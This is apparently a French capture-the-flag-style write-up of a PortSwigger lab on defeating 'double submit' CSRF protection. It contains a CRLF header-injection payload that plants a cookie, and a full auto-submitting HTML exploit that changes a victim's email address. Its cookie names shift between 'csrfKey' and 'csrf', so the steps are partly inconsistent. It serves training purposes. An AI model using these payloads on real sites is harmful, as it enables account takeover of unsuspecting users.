---
icon: repeat
---

# CSRF avrc jeton dupliqué dans un cookie (double submit)

### CSRF where token is duplicated in cookie

{% embed url="https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-duplicated-in-cookie" %}

#### Description

La fonctionnalité de changement d’e-mail de ce laboratoire est vulnérable à une attaque CSRF. Le site essaie d’utiliser la technique fragile du **« double submit »** : le même jeton CSRF est présent à la fois dans un champ de formulaire et dans un cookie. Cette protection est insuffisante si un attaquant peut forger une requête cross-site qui envoie un champ `csrf` contenant la même valeur.

#### Objectif

Héberger sur votre **exploit server** une page HTML qui, lorsque la visiteuse/le visiteur l’affiche, soumettra automatiquement une requête POST pour changer son adresse e-mail (résoudre le laboratoire).

#### Accès (identifiants)

Vous pouvez vous connecter avec : `wiener : peter`

#### Observations importantes (issues des essais)

* La valeur du jeton CSRF dans le formulaire et la valeur du cookie sont identiques.

<figure><img src="../../.gitbook/assets/{A3218078-13B3-4C73-9A10-813EFAC89345}.png" alt=""><figcaption></figcaption></figure>

#### Exemple d’injection CRLF (dans la barre d’adresse ou paramètre `search`)

<figure><img src="../../.gitbook/assets/{8DD3F6C9-958F-4354-AF2F-910DC7788C95}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{D899D3B8-734D-4EAD-8E24-41CB546AF894}.png" alt="" width="421"><figcaption></figcaption></figure>

```
hello%0d%0aSet-Cookie:%20csrfKey=qzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO
```

<figure><img src="../../.gitbook/assets/{C1986027-DA73-4D03-B999-244597E18743}.png" alt=""><figcaption></figcaption></figure>

* Pour forcer l’envoi du cookie dans un contexte cross-site, il est utile de définir `SameSite=None` sur le cookie.

```
hello Set-Cookie: csrfKey=qzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO; SameSite=none

hello%0d%0aSet-Cookie:%20csrfKey%3dqzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO%3b%20SameSite%3dnone
```

#### Exploit HTML à déposer sur l’exploit server

Voici un exemple de page qui place la valeur du jeton CSRF dans le champ `csrf`, définit l’e-mail ciblé, puis soumet le formulaire automatiquement en profitant de la requête d’image (qui déclenche la tentative d’écriture du cookie via la recherche) :

```html
<form class="login-form" name="change-email-form" action="https://0a0c00eb04620591804903aa00c900fd.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="hacked@jord4n.pro">
      <input required="" type="hidden" name="csrf" value="qzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO">
</form>

<img  src="https://0a0c00eb04620591804903aa00c900fd.web-security-academy.net/?search=hello%0d%0aSet-Cookie:%20csrf%3dqzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO%3b%20SameSite%3dnone" onerror="document.forms[0].submit();"> 
```
